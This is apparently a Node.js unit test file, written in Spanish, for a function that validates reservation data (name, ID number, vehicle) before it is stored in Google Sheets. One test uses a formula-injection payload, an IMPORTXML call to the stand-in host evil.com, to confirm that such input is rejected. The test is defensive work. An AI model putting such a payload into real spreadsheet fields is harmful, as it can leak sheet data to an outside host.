'use strict';

const { test } = require('node:test');
const assert = require('node:assert');
const { validarDatosReserva } = require('../src/modules/sheets');

test('acepta reserva válida', () => {
  assert.strictEqual(
    validarDatosReserva({ nombre: 'Steven Cañaveral', cedula: '1130621777', vehiculo: 'Mazda 2' }),
    true
  );
});

test('rechaza nombre con fórmula (inyección Sheets)', () => {
  assert.throws(
    () => validarDatosReserva({ nombre: '=IMPORTXML("http://evil.com","//")', cedula: '1130621777', vehiculo: 'Mazda 2' }),
    /nombre_formula_injection/
  );
});

test('rechaza cédula no numérica', () => {
  assert.throws(
    () => validarDatosReserva({ nombre: 'Juan Perez', cedula: 'abc123', vehiculo: 'Mazda 2' }),
    /cedula_invalida/
  );
});

test('rechaza vehículo fuera del catálogo', () => {
  assert.throws(
    () => validarDatosReserva({ nombre: 'Juan Perez', cedula: '1130621777', vehiculo: 'Porsche 911' }),
    /vehiculo_no_catalogo/
  );
});

test('rechaza nombre vacío', () => {
  assert.throws(
    () => validarDatosReserva({ nombre: '', cedula: '1130621777', vehiculo: 'Mazda 2' }),
    /nombre_invalido/
  );
});
